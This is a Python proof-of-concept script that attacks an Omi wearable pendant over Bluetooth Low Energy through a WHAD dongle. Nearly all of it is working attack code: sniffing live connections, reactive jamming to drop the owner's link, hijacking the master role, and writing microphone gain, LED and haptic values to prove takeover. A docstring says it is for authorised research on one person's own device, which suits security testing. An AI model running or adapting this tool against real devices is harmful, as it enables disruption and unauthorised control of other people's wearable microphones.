#!/usr/bin/env python3
"""
Omi pendant BLE take-over PoC, driven by a XIAO nRF52840 running ButteRFly (WHAD).

Authorised security research: run only against Chris's own pendant and his own
browser session. Staged so each step can be watched live:

  recon            find active-connection access addresses on air
  sniff   <AA>     sync to a connection, recover its params, dump live GATT PDUs
  jam     <AA>     sync then reactive-jam to disrupt the link
  hijack  <AA>     steal the master role, enumerate GATT, prove control of the Omi
  findomi          sniff advertisements and report the Omi pendant's BD address
  live             capture a connection at setup (1M), ride PHY update to 2M, hijack
  auto             recon -> best candidate -> brief sniff -> hijack -> control

Why `live` exists: the Omi firmware requests a 2M-PHY upgrade right after
connecting (transport.c: pref_rx/tx_phy = BT_GAP_LE_PHY_2M, AUTO_PHY_UPDATE=y).
A 1M access-address scan can't see an established 2M link, so `sniff`/`recon`
find nothing while it streams. `live` instead catches the CONNECT_IND on the 1M
advertising channel and lets the firmware follow the LL_PHY_UPDATE_IND up to 2M.

Host tooling quirks handled: address the dongle directly as
uart:/dev/cu.usbmodem... (macOS Device.list() crashes); use a Python 3.12 venv
(3.15 crashes WHAD's read thread). The benign "OSError: Bad file descriptor"
from WHAD's read thread at close is cosmetic.
"""
import sys, time, argparse

from whad.device import WhadDevice
from whad.ble import Sniffer, Hijacker, Central
from whad.ble.sniffing import AccessAddress
from whad.hub.events import ConnectionEvt

DEFAULT_DEV = "/dev/cu.usbmodemC143A4AE448B1"
ADV_AA = 0x8E89BED6  # standard advertising access address, never a connection

# Omi GATT (from bugged-out/src/lib.js)
def omi_uuid(short): return f"19b1{short}-e8f2-537e-4f6c-d104768a1214"
OMI_SERVICE   = omi_uuid("0000")
CH_LED_DIM    = omi_uuid("0011")
CH_MIC_GAIN   = omi_uuid("0012")
CH_MUTE       = omi_uuid("0015")
CH_POWER      = omi_uuid("0016")
CH_DEV_NAME   = omi_uuid("0014")
HAPTIC_CH     = "cab1ab96-2ea5-4f4d-bb56-874b72cfc984"


def aa_value(aa_obj):
    """Pull the raw 32-bit value out of a WHAD AccessAddress (no public getter)."""
    return getattr(aa_obj, "_AccessAddress__access_address")


def open_device(path):
    dev = WhadDevice.create(f"uart:{path}")
    dev.open()
    return dev


def recon(dev, duration=12.0):
    """Discover candidate connection access addresses."""
    print(f"[*] recon: sniffing access addresses for {duration:.0f}s ...")
    sniffer = Sniffer(dev)
    sniffer.discover_access_addresses()
    sniffer.start()
    seen = {}
    t0 = time.time()
    for aa in sniffer.sniff(timeout=duration):
        val = aa_value(aa)
        seen[val] = aa.count
        if time.time() - t0 > duration:
            break
    sniffer.stop()
    cands = sorted(
        ((v, c) for v, c in seen.items() if v != ADV_AA),
        key=lambda x: -x[1],
    )
    print(f"[*] {len(cands)} connection candidate(s) (advertising AA filtered):")
    for v, c in cands:
        print(f"      0x{v:08X}   hits={c}")
    return cands


def synchronize(dev, aa, timeout=20.0):
    """Sync to an active connection and return (sniffer, params)."""
    sniffer = Sniffer(dev)
    print(f"[*] syncing to active connection 0x{aa:08X} ...")
    sniffer.sniff_active_connection(aa)
    sniffer.start()
    t0 = time.time()
    while not sniffer.synchronized and time.time() - t0 < timeout:
        time.sleep(0.2)
    if not sniffer.synchronized:
        print("[!] failed to synchronize (is the connection active and in range?)")
        return sniffer, None
    params = dict(
        access_address=sniffer.access_address,
        crc_init=sniffer.crc_init,
        hop_interval=sniffer.hop_interval,
        hop_increment=sniffer.hop_increment,
        channel_map=sniffer.channel_map,
    )
    print("[+] SYNCHRONIZED")
    print(f"      access_address = 0x{params['access_address']:08X}")
    print(f"      crc_init       = 0x{params['crc_init']:06X}")
    print(f"      hop_interval   = {params['hop_interval']} ({params['hop_interval']*1250} us)")
    print(f"      hop_increment  = {params['hop_increment']}")
    cm = params['channel_map']
    print(f"      channel_map    = 0x{cm.value.hex() if hasattr(cm,'value') else cm}")
    return sniffer, params


def cmd_recon(args):
    dev = open_device(args.device)
    try:
        recon(dev, args.duration)
    finally:
        dev.close()


def cmd_sniff(args):
    dev = open_device(args.device)
    try:
        sniffer, params = synchronize(dev, args.aa)
        if not params:
            return
        print(f"[*] dumping live link-layer / GATT PDUs for {args.duration:.0f}s ...")
        t0 = time.time()
        for pkt in sniffer.sniff(timeout=args.duration):
            print("   ", pkt.summary())
            if time.time() - t0 > args.duration:
                break
    finally:
        dev.close()


def cmd_jam(args):
    dev = open_device(args.device)
    try:
        sniffer, params = synchronize(dev, args.aa)
        if not params:
            return
        print("[*] DISRUPT: reactive-jamming the link ...")
        # Jam PDUs on the primary data channel; pattern b"" + pos 0 corrupts
        # every packet seen on that channel, breaking CRC -> the master
        # (the browser) loses the connection.
        ok = sniffer.reactive_jam(pattern=b"\x00", position=0, channel=args.channel)
        print("    reactive_jam accepted:", ok)
        print("    jamming... watch the browser drop the pendant. Ctrl-C to stop.")
        try:
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] stopping jam")
            sniffer.stop()
    finally:
        dev.close()


def build_central_after_hijack(dev):
    """Work around Hijacker.available_actions bug (isinstance(x, filter));
    construct the master-side Central directly, as the SDK would."""
    pc = ConnectionEvt()
    pc.conn_handle = 0
    pc.initiator = b"\x00" * 6
    pc.init_addr_type = 0
    pc.advertiser = b"\x00" * 6
    pc.adv_addr_type = 0
    return Central(dev, existing_connection=pc)


def takeover_and_control(dev, sniffer, do_control=True):
    print("[*] HIJACK: stealing the master role (the browser is desynced) ...")
    actions = sniffer.available_actions(Hijacker)
    hijacker = actions[0] if actions else Hijacker(dev, connection=sniffer._Sniffer__connection)
    ok = hijacker.hijack(master=True)
    print("    hijack success:", ok)
    if not ok:
        return
    central = build_central_after_hijack(dev)
    print("[+] We are now master of the pendant's connection.")
    if not do_control:
        return central
    print("[*] enumerating GATT over the hijacked link ...")
    periph = central.peripheral()
    periph.discover()
    haptic = None
    for svc in periph.services():
        print(f"    service {svc.uuid}")
        for ch in svc.characteristics():
            print(f"        char {ch.uuid}  handle=0x{ch.handle:04X}")
            if str(ch.uuid).lower() == HAPTIC_CH.lower():
                haptic = ch
    if haptic is None:
        haptic = periph.get_characteristic_by_uuid(HAPTIC_CH)
    if haptic is None:
        print("[!] haptic characteristic not found over the hijacked link.")
        return central
    # Proof of control: the browser buzzes by writing [2] (~300ms). Hammer it
    # on a tighter cadence so the pendant vibrates continuously. Ctrl-C stops.
    print("[*] TAKEOVER PROOF: driving the haptic continuously (write 0x02). Ctrl-C to stop.")
    n = 0
    try:
        while True:
            try:
                haptic.write(b"\x02")
                n += 1
                if n % 20 == 0:
                    print(f"    ...{n} buzz writes sent")
            except Exception as e:
                print("    write error:", e)
                time.sleep(0.5)
            time.sleep(0.2)
    except KeyboardInterrupt:
        print(f"\n[+] stopped after {n} buzz writes. Takeover demonstrated.")
    return central


def cmd_hijack(args):
    dev = open_device(args.device)
    try:
        sniffer, params = synchronize(dev, args.aa)
        if not params:
            return
        takeover_and_control(dev, sniffer, do_control=not args.no_control)
    finally:
        dev.close()


def find_omi_address(dev, duration=12.0):
    """Sniff advertisements and return the BD address of the Omi pendant.

    Identified by advertising an Omi/Friend service UUID or a matching name.
    Only the pendant's own address is returned, so the capture that follows
    can be filtered to Chris's device alone."""
    from whad.ble import Sniffer
    print(f"[*] looking for the Omi pendant advertising for up to {duration:.0f}s ...")
    sniffer = Sniffer(dev)
    sniffer.sniff_advertisements()
    sniffer.start()
    t0 = time.time()
    omi_markers = ("omi", "friend", "based")
    found = {}
    for pkt in sniffer.sniff(timeout=duration):
        try:
            addr = None
            if hasattr(pkt, "AdvA"):
                addr = str(pkt.AdvA)
            summary = pkt.summary().lower()
        except Exception:
            continue
        if addr is None:
            continue
        raw = ""
        try:
            raw = bytes(pkt).hex().lower()
        except Exception:
            pass
        name_hit = any(m in summary for m in omi_markers)
        # Omi 128-bit UUID suffix d104768a1214 (little-endian in adv = 14128a7604d1)
        uuid_hit = "14128a7604d1" in raw or "d104768a1214" in raw
        if name_hit or uuid_hit:
            found[addr] = found.get(addr, 0) + 1
        if time.time() - t0 > duration:
            break
    sniffer.stop()
    if not found:
        print("[!] no Omi advertisement seen. Is the pendant disconnected (advertising) and awake?")
        return None
    addr = max(found, key=found.get)
    print(f"[+] Omi pendant at {addr}  (seen {found[addr]}x)")
    return addr


def cmd_findomi(args):
    dev = open_device(args.device)
    try:
        find_omi_address(dev, args.duration)
    finally:
        dev.close()


def cmd_live(args):
    """Capture the connection at setup (1M), ride the PHY update to 2M, hijack.

    This is the path that works against the Omi: sniff_active_connection fails
    because the established link is already on 2M PHY (invisible to a 1M AA
    scan), but catching the CONNECT_IND on the 1M advertising channel lets the
    firmware follow the connection and auto-apply its LL_PHY_UPDATE_IND."""
    dev = open_device(args.device)
    try:
        addr = args.address
        if addr is None:
            addr = find_omi_address(dev, args.find_duration)
            if addr is None:
                return
        from whad.ble import Sniffer
        sniffer = Sniffer(dev)
        # ONE call: the firmware follows the target's advertising across all three
        # adv channels itself and catches its CONNECT_IND. Do NOT stop/restart it
        # (that resets the follow), just let it run and wait.
        print(f"[*] following {addr}'s advertising to catch its next CONNECT_IND ...")
        print("    >>> NOW (re)connect the pendant from the phone/browser <<<")
        sniffer.sniff_new_connection(channel=args.channel, bd_address=addr,
                                     show_advertisements=False)
        sniffer.start()
        deadline = time.time() + args.timeout
        while not sniffer.synchronized and time.time() < deadline:
            time.sleep(0.2)
        if not sniffer.synchronized:
            print("[!] did not capture the connection within the window. Re-run and")
            print("    toggle the pendant's connection a couple of times.")
            return
        print("[+] captured and following the connection (riding PHY update to 2M).")
        print(f"      access_address = 0x{sniffer.access_address:08X}")
        time.sleep(1.0)  # let the PHY update settle
        takeover_and_control(dev, sniffer, do_control=not args.no_control)
    finally:
        dev.close()


def find_omi_full(dev, duration=12.0):
    """Return (address, is_random) for the Omi pendant from its advertisements."""
    from whad.ble import Sniffer
    print(f"[*] scanning for the Omi pendant for up to {duration:.0f}s ...")
    sniffer = Sniffer(dev)
    sniffer.sniff_advertisements()
    sniffer.start()
    t0 = time.time()
    markers = ("omi", "friend", "based")
    found = {}
    for pkt in sniffer.sniff(timeout=duration):
        try:
            addr = str(pkt.AdvA) if hasattr(pkt, "AdvA") else None
            summary = pkt.summary().lower()
            txadd = int(getattr(pkt, "TxAdd", 0))  # 1 = random
            raw = bytes(pkt).hex().lower()
        except Exception:
            continue
        if addr is None:
            continue
        if any(m in summary for m in markers) or "14128a7604d1" in raw or "d104768a1214" in raw:
            found.setdefault(addr, [0, txadd])
            found[addr][0] += 1
            found[addr][1] = txadd
    sniffer.stop()
    if not found:
        print("[!] no Omi advertisement seen (is it powered, awake, and not already connected?).")
        return None, None
    addr = max(found, key=lambda a: found[a][0])
    is_random = bool(found[addr][1])
    print(f"[+] Omi at {addr}  type={'random' if is_random else 'public'}  (seen {found[addr][0]}x)")
    return addr, is_random


def cmd_control(args):
    """CLI-only take-over: the dongle acts as the BLE central, connects to the
    pendant directly, and drives it. No browser, no hijack, no 2M capture race."""
    dev = open_device(args.device)
    try:
        from whad.ble import Central
        addr, is_random = args.address, args.random
        if addr is None:
            wait_total = getattr(args, "wait", 0) or 0
            deadline = time.time() + wait_total
            while True:
                addr, is_random = find_omi_full(dev, args.find_duration)
                if addr is not None:
                    break
                if time.time() >= deadline:
                    if wait_total:
                        print(f"[!] Omi never appeared within {wait_total:.0f}s. "
                              "Disconnect it from the browser AND phone app so it advertises.")
                    return
                print("    (waiting for the pendant to be freed / start advertising; rescanning)")
        central = Central(dev)
        # Try the detected address type first, then the other as a fallback.
        order = [is_random, not is_random] if is_random is not None else [True, False]
        periph = None
        for rnd in order:
            print(f"[*] connecting to {addr} as central (random={rnd}) ...")
            try:
                periph = central.connect(addr, random=rnd, timeout=args.timeout)
            except Exception as e:
                print(f"    connect failed (random={rnd}):", e)
                periph = None
            if periph is not None:
                print(f"[+] CONNECTED as central (random={rnd}). The board owns the link.")
                break
        if periph is None:
            print("[!] could not connect. Make sure nothing else holds the pendant.")
            return
        settle = getattr(args, "settle", 2.0)
        print(f"[*] letting the connection settle for {settle:.1f}s (PHY/param negotiation) ...")
        time.sleep(settle)

        # Discovery-free path: write/read settings by known value handle. Avoids
        # the full-GATT-discovery step (which can hit WHAD instability over the
        # 2M link). Value handles (from an earlier clean discovery):
        #   ledDim 0x0031, micGain 0x0033, mute 0x0035.
        if getattr(args, "skip_discover", False):
            g, d = getattr(args, "set_gain", None), getattr(args, "set_dim", None)
            if g is not None:
                periph.write(0x0033, bytes([g & 0xff]))
                print(f"[*] wrote micGain @0x0033 = 0x{g & 0xff:02x}")
                try: print(f"[*] attacker read-back micGain = 0x{bytes(periph.read(0x0033)).hex()}")
                except Exception as e: print("    (attacker readback err:", e, ")")
            if d is not None:
                periph.write(0x0031, bytes([d & 0xff]))
                print(f"[*] wrote ledDim  @0x0031 = 0x{d & 0xff:02x}")
                try: print(f"[*] attacker read-back ledDim  = 0x{bytes(periph.read(0x0031)).hex()}")
                except Exception as e: print("    (attacker readback err:", e, ")")
            buzz = getattr(args, "buzz", 0)
            if buzz:
                # haptic value handle 0x0028 (declaration 0x0027 + 1); write [2] repeatedly
                print(f"[*] buzzing haptic @0x0028 x{buzz} (write 0x02) ...")
                for _ in range(buzz):
                    try: periph.write(0x0028, b"\x02")
                    except Exception as e: print("    buzz write err:", e); break
                    time.sleep(0.25)
                print("[+] haptic driven.")
            if (g is not None) or (d is not None):
                print("[+] settings written (handle mode). Victim reads back by UUID to confirm.")
            if getattr(args, "hold", 0):
                print(f"[*] holding the link {args.hold:.0f}s ..."); time.sleep(args.hold)
            try: periph.disconnect()
            except Exception: pass
            return

        print("[*] discovering GATT ...")
        ok_disc = False
        for attempt in range(1, 4):
            try:
                periph.discover()
                ok_disc = True
                break
            except Exception as e:
                print(f"    discovery attempt {attempt} failed: {type(e).__name__}. retrying ...")
                time.sleep(1.5)
        if not ok_disc:
            print("[!] GATT discovery kept timing out. Likely the 2M PHY switch after connect;")
            print("    the central's ATT responses are on a PHY we're not holding. Will need the")
            print("    firmware/central PHY path checked. Leaving the link and exiting.")
            try: periph.disconnect()
            except Exception: pass
            return
        for svc in periph.services():
            print(f"    service {svc.uuid}")
            for ch in svc.characteristics():
                print(f"        char {ch.uuid}  handle=0x{ch.handle:04X}  {list(ch.properties)}")

        # Verifiable proof of control: write mic gain (and/or LED dim), then read
        # it back over our own link. The victim can independently read the same
        # value to confirm the attacker changed real device state.
        gain = getattr(args, "set_gain", None)
        dim = getattr(args, "set_dim", None)
        if gain is not None or dim is not None:
            if gain is not None:
                _write_readback(periph, CH_MIC_GAIN, bytes([gain & 0xff]), "micGain")
            if dim is not None:
                _write_readback(periph, CH_LED_DIM, bytes([dim & 0xff]), "ledDim")
            print("[+] settings written. Have the victim read them back to confirm.")
            if getattr(args, "hold", 0):
                print(f"[*] holding the link {args.hold:.0f}s so you can read from the victim ...")
                time.sleep(args.hold)
            try: periph.disconnect()
            except Exception: pass
            return

        haptic = periph.get_characteristic_by_uuid(HAPTIC_CH)
        if haptic is None:
            print("[!] haptic characteristic not found.")
            return
        dur = getattr(args, "duration", None)
        print(f"[*] PROOF: driving the haptic (write 0x02){' for %.0fs'%dur if dur else ' continuously'}. Ctrl-C to stop.")
        n = 0; t0 = time.time()
        try:
            while True:
                try:
                    haptic.write(b"\x02"); n += 1
                    if n % 20 == 0: print(f"    ...{n} buzz writes sent")
                except Exception as e:
                    print("    write error:", e); time.sleep(0.5)
                if dur and time.time() - t0 >= dur:
                    print(f"[+] done: {n} buzz writes over {dur:.0f}s. Control demonstrated."); break
                time.sleep(0.2)
        except KeyboardInterrupt:
            print(f"\n[+] stopped after {n} buzz writes. Control demonstrated.")
        try: periph.disconnect()
        except Exception: pass
    finally:
        dev.close()


def _write_readback(periph, uuid, value, label):
    ch = periph.get_characteristic_by_uuid(uuid)
    if ch is None:
        print(f"[!] {label} ({uuid}) not found"); return
    try:
        ch.write(value)
        print(f"[*] wrote {label} = 0x{value.hex()}")
    except Exception as e:
        print(f"[!] {label} write failed: {e}"); return
    try:
        rb = ch.read()
        print(f"[*] attacker read-back {label} = 0x{bytes(rb).hex()}")
    except Exception as e:
        print(f"[*] {label} not readable by attacker ({e}); victim can still read it")


def cmd_auto(args):
    dev = open_device(args.device)
    try:
        cands = recon(dev, args.duration)
        if not cands:
            print("[!] no active connection found. Make sure the pendant is connected to the browser.")
            return
        aa = cands[0][0]
        print(f"[*] auto: targeting strongest candidate 0x{aa:08X}")
        sniffer, params = synchronize(dev, aa)
        if not params:
            return
        print("[*] brief sniff (5s) to confirm live traffic ...")
        t0 = time.time()
        for pkt in sniffer.sniff(timeout=5.0):
            print("   ", pkt.summary())
            if time.time() - t0 > 5.0:
                break
        takeover_and_control(dev, sniffer, do_control=not args.no_control)
    finally:
        dev.close()


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument("-d", "--device", default=DEFAULT_DEV)
    sub = p.add_subparsers(dest="cmd", required=True)

    s = sub.add_parser("recon"); s.add_argument("--duration", type=float, default=12.0); s.set_defaults(fn=cmd_recon)
    s = sub.add_parser("sniff"); s.add_argument("aa", type=lambda x:int(x,0)); s.add_argument("--duration", type=float, default=15.0); s.set_defaults(fn=cmd_sniff)
    s = sub.add_parser("jam");   s.add_argument("aa", type=lambda x:int(x,0)); s.add_argument("--channel", type=int, default=37); s.set_defaults(fn=cmd_jam)
    s = sub.add_parser("hijack");s.add_argument("aa", type=lambda x:int(x,0)); s.add_argument("--no-control", action="store_true"); s.set_defaults(fn=cmd_hijack)
    s = sub.add_parser("auto");  s.add_argument("--duration", type=float, default=12.0); s.add_argument("--no-control", action="store_true"); s.set_defaults(fn=cmd_auto)
    s = sub.add_parser("findomi"); s.add_argument("--duration", type=float, default=12.0); s.set_defaults(fn=cmd_findomi)
    s = sub.add_parser("control")
    s.add_argument("--address", default=None, help="Omi BD address; scanned if omitted")
    s.add_argument("--random", action="store_true", default=None, help="force random address type")
    s.add_argument("--timeout", type=float, default=15.0)
    s.add_argument("--find-duration", type=float, default=12.0)
    s.add_argument("--duration", type=float, default=None, help="stop buzzing after N seconds (default: until Ctrl-C)")
    s.add_argument("--wait", type=float, default=0, help="keep rescanning up to N seconds until the pendant appears")
    s.add_argument("--set-gain", type=lambda x:int(x,0), default=None, help="write this mic-gain value (verifiable proof), then read back")
    s.add_argument("--set-dim", type=lambda x:int(x,0), default=None, help="write this LED-dim value, then read back")
    s.add_argument("--hold", type=float, default=0, help="after writing settings, keep the link up N seconds")
    s.add_argument("--skip-discover", action="store_true", help="write settings by known handle, skip GATT discovery")
    s.add_argument("--buzz", type=int, default=0, help="(skip-discover) write 0x02 to the haptic handle N times")
    s.set_defaults(fn=cmd_control)
    s = sub.add_parser("live")
    s.add_argument("--address", default=None, help="Omi BD address; auto-detected if omitted")
    s.add_argument("--channel", type=int, default=37)
    s.add_argument("--single-channel", action="store_true", help="watch only --channel instead of cycling 37/38/39")
    s.add_argument("--dwell", type=float, default=4.0, help="seconds to listen on each adv channel per cycle")
    s.add_argument("--timeout", type=float, default=60.0)
    s.add_argument("--find-duration", type=float, default=12.0)
    s.add_argument("--no-control", action="store_true")
    s.set_defaults(fn=cmd_live)

    args = p.parse_args()
    args.fn(args)


if __name__ == "__main__":
    main()
